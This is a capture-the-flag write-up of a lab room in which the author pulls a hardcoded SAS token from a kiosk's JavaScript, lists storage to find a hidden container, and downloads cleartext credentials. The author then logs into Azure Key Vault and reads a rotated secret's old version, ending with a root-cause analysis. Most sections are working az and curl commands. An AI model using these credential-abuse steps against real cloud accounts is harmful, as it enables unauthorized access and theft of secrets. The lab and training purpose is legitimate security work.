# **CryptoCabana**

Room: https://tryhackme.com/room/hh-cryptocabana-f81cac95

Author: xG//05t
Date: August 04, 2026

> **Note:** This document is an after-action record produced for professional development and internal training. All activity was performed against a sanctioned Hacker Holidays lab target.

> **Scenario:** A guest backed up their wallet recovery phrase into the CryptoCabana kiosk, which promised "Backed up. Sleep easy." Their wallet later signed a transaction they never authorized. The objective was to identify what the kiosk trusts to reach into storage on its own, and to measure how far that trust extends.

# **Summary**

CryptoCabana is a seed-phrase backup kiosk hosted as an Azure Storage static website. The single client-side script, `app.js`, ships a hardcoded account-level SAS token scoped for read and list across the entire blob service, with a validity window running to the year 2099. That token is served to every visitor before any interaction.

The token's service-level list permission exposes an undisclosed `vault` container that the kiosk's own code never references. That container holds the victim's recovery phrase in cleartext and a service-account credential blob. The service principal in that blob authenticates to an Azure Key Vault. Three secret shards in the vault reassemble into the flag, but the middle shard has been rotated and its current version is a decoy. Because Key Vault retains prior secret versions and does not enforce version-level access control, the pre-rotation value remains readable to the same identity. The flag is recovered by pulling the older version of `key-shard-2` explicitly.

Flag: `THM{n0t_ur_k3ys_n0t_ur_c01ns!}`

# **Attack Chain**

```
Static website landing page (app.js)
        |
        v
Hardcoded account SAS  (ss=b srt=sco sp=rl, valid to 2099)
        |
        v
Blob service list  ->  discover undisclosed 'vault' container
        |
        v
vault/backup-service-account.json  ->  plaintext service principal
        |
        v
az login --service-principal  ->  Key Vault ccabana-kv-f5scjagc
        |
        v
Secret versioning  ->  read pre-rotation value of key-shard-2
        |
        v
Reassemble shards 1 + 2(old) + 3  ->  THM{n0t_ur_k3ys_n0t_ur_c01ns!}
```

# **1. Enumerating the Static Site**

The target is an Azure Storage static website endpoint (`*.z13.web.core.windows.net`), which tells us the storage account name is `cryptocabanaf5scjagc` and the page is served from the account's `$web` container.

Pulled the landing page and enumerated linked assets:

```
curl -s https://cryptocabanaf5scjagc.z13.web.core.windows.net/ | tee index.html
grep -oE 'src="[^"]+"|href="[^"]+"' index.html
```

The page references exactly one asset, `app.js`. No source map is served (`app.js.map` returns 404). The response headers confirm the Azure Web endpoint and leak nothing further.

# **2. Reading the Client-Side Credential**

Pulled the script:

```
curl -s https://cryptocabanaf5scjagc.z13.web.core.windows.net/app.js | tee app.js
```

`app.js` defines the storage account, a target container, and a SAS token as top-level constants:

```
const STORAGE_ACCOUNT = "cryptocabanaf5scjagc";
const BACKUPS_CONTAINER = "backups";
const BACKUP_SAS = "?sv=2022-11-02&ss=b&srt=sco&sp=rl&se=2099-12-31T23:59:59Z&st=2024-01-01T00:00:00Z&spr=https&sig=...";
```

The `backupPhrase()` function builds a blob URL and issues a `PUT` to write the phrase. Because a static website endpoint serves bytes and runs no server-side code, whatever authenticates that write has to be present in the client, in the clear. This token is it.

The token parameters are the finding:

```
ss  = b       blob service
srt = sco     service + container + object (every resource tier)
sp  = rl      read + list
st  = 2024-01-01  ->  se = 2099-12-31   (roughly a 75 year window)
spr = https   the only restriction present
```

A kiosk that needs to write one blob should carry a container-scoped service SAS with `sp=cw`, short-dated, ideally a user delegation SAS. What ships instead is an account SAS with read and list across the whole blob service and no meaningful expiry. Note also that `sp=rl` contains no `w` or `c`, so `backupPhrase()`'s `PUT` would return 403. The kiosk's advertised function does not work. This becomes relevant in section 6.

# **3. Discovering the Undisclosed Container**

`srt=s` grants service-level operations, which includes listing containers. Used the token to enumerate the account:

```
SAS='sv=2022-11-02&ss=b&srt=sco&sp=rl&se=2099-12-31T23:59:59Z&st=2024-01-01T00:00:00Z&spr=https&sig=...'
az storage container list --account-name cryptocabanaf5scjagc --sas-token "$SAS" -o table
```

Three containers returned:

```
$web
backups
vault
```

`app.js` only ever references `backups`. The `vault` container is never named anywhere the kiosk points a visitor. It is reachable purely because the SAS token carried service-level list rights it did not need. This is the pivot the itinerary describes.

# **4. Looting the Containers**

Listed each container:

```
az storage blob list --account-name cryptocabanaf5scjagc --sas-token "$SAS" -c backups -o table
az storage blob list --account-name cryptocabanaf5scjagc --sas-token "$SAS" -c vault -o table
az storage blob list --account-name cryptocabanaf5scjagc --sas-token "$SAS" -c '$web' -o table
```

`$web` holds only `app.js` and `index.html`. `backups` is empty, including soft-deleted blobs (`--include d`), which confirms the kiosk never successfully stored anything. `vault` holds two objects:

```
backup-service-account.json    360 bytes    application/json
seed_phrase.txt                 88 bytes    application/octet-stream
```

Downloaded both:

```
az storage blob download --account-name cryptocabanaf5scjagc --sas-token "$SAS" -c vault -n seed_phrase.txt -f ./seed_phrase.txt
az storage blob download --account-name cryptocabanaf5scjagc --sas-token "$SAS" -c vault -n backup-service-account.json -f ./backup-service-account.json
```

`seed_phrase.txt` is the victim's recovery phrase in cleartext:

```
velvet cabana rebuild scatter obvious wallet drift lagoon punchline receipt orbit shrimp
```

This is the impact artifact and the answer to the scenario's opening: the phrase the kiosk promised to keep behind glass, readable by anyone who loaded the landing page. It is not a functional BIP-39 mnemonic (`punchline` exceeds the eight-character word cap and `cabana` is not on the wordlist), so there is nothing to recover from it. It is evidence, not a puzzle input.

`backup-service-account.json` is a plaintext service principal:

```
{
  "client_id": "<CLIENT_ID>",
  "client_secret": "<AZURE_CLIENT_SECRET>",
  "key_vault_name": "ccabana-kv-f5scjagc",
  "key_vault_uri": "https://ccabana-kv-f5scjagc.vault.azure.net/",
  "note": "CryptoCabana backup automation account. Rotate this if it ever leaves the vault. -- IT",
  "tenant_id": "<TENANT_ID>"
}
```

This is the second, more valuable key set. The credential the kiosk trusts to reach into storage sits at rest in cleartext, in a container the same token can read.

# **5. Authenticating to Key Vault**

Logged in as the service principal in an isolated config directory to keep the room's credentials separate from any personal Azure context:

```
export AZURE_CONFIG_DIR=~/Desktop/2026_HackerHolidays/Day09_CryptoCabana/.azcfg
az login --service-principal \
  -u <CLIENT_ID> \
  -p <AZURE_CLIENT_SECRET> \
  --tenant <TENANT_ID> \
  --allow-no-subscriptions
```

The single quotes around the secret matter (`~` and `-` would otherwise be mangled). Login landed subscription `Az-Subs-CTF`, resource group `cryptocabana-rg`, region `eastus`.

Listed the vault secrets:

```
az keyvault secret list --vault-name ccabana-kv-f5scjagc -o table
```

Four secrets: `key-shard-1`, `key-shard-2`, `key-shard-3`, and `master-key`. `master-key` carries an expiry of `2020-01-01` but is still enabled.

# **6. Recovering the Rotated Secret Version**

Enumerated versions on every secret before reading any value:

```
for s in key-shard-1 key-shard-2 key-shard-3 master-key; do
  echo "=== $s ==="
  az keyvault secret list-versions --vault-name ccabana-kv-f5scjagc --name "$s" \
    --query "[].{ver:id, created:attributes.created, enabled:attributes.enabled}" -o table
done
```

`key-shard-2` is the only secret with two versions, created two seconds apart:

```
3d6492d2c6f74123bc754a9ded22b2a0    2026-07-28T01:05:05Z
c922c422ffb34671a902389c372314f1    2026-07-28T01:05:07Z   (current)
```

Read the current values:

```
key-shard-1   ->  THM{n0t_ur
key-shard-2   ->  Rotated this after IT flagged it -- old value should still be recoverable if you know where to look.
key-shard-3   ->  ur_c01ns!}
master-key    ->  (Forbidden) ForbiddenByRbac
```

The current `key-shard-2` is a taunt, not a value. Rotating a Key Vault secret creates a new version and leaves the prior version intact and readable. `secrets/get` on the current value implies the same on every prior version unless the access policy was explicitly tightened per version, and this vault does not do that. Pulled the pre-rotation version by ID:

```
az keyvault secret show --vault-name ccabana-kv-f5scjagc \
  --name key-shard-2 --version 3d6492d2c6f74123bc754a9ded22b2a0 --query value -o tsv
```

```
_k3ys_n0t_
```

`master-key` returned `ForbiddenByRbac`. The vault is in RBAC mode, the service principal holds `getSecret` on the three shards but not on `master-key`, and it cannot read `roleAssignments` to enumerate why (`az role assignment list` returns empty for the same reason). `master-key` was never on the solution path. The Forbidden response is verbose and leaks the subscription ID, resource group, region, and the service principal object ID `852d18bd-f951-4f8a-a0ed-ce3788609245`, which is a finding in itself.

# **7. Reassembling the Flag**

```
key-shard-1                   ->  THM{n0t_ur
key-shard-2 (pre-rotation)    ->  _k3ys_n0t_
key-shard-3                   ->  ur_c01ns!}
```

```
THM{n0t_ur_k3ys_n0t_ur_c01ns!}
```

# **8. Root Cause Analysis**

Five independent failures form the chain. Breaking any one of them stops the engagement.

1. **Over-scoped, long-lived SAS in client-side code.** The kiosk needed container-scoped write for a few minutes. It shipped account-wide read and list valid to 2099, served to every anonymous visitor. `srt=s` alone is what exposed the `vault` container.

2. **Undisclosed container reachable by service-level list.** Sensitive data was placed in `vault` on the assumption that nothing pointed to it. The same token that runs the kiosk could enumerate it.

3. **Service principal credentials at rest in cleartext.** `backup-service-account.json` put a working client secret in blob storage, next to the data it was meant to protect. The account's own note ("Rotate this if it ever leaves the vault") documents the exact condition that occurred.

4. **No version-level access control in Key Vault.** Rotation was treated as remediation, but the pre-rotation value stayed readable to the same identity for eleven days. Rotation only helps if the exposed version is disabled or the secret is deleted and recreated.

5. **Incident response that closed nothing.** The blob timestamps show the victim phrase written 07-16, the service account 07-19, and `app.js` last modified 07-28, roughly three hours after the `key-shard-2` rotation. IT rotated the secret and narrowed the SAS (stripping `w`, which is why the kiosk no longer functions), but never removed the leaked credential blob, never disabled the old secret version, and never deleted the exposed phrase. Every artifact in the chain survived the response.
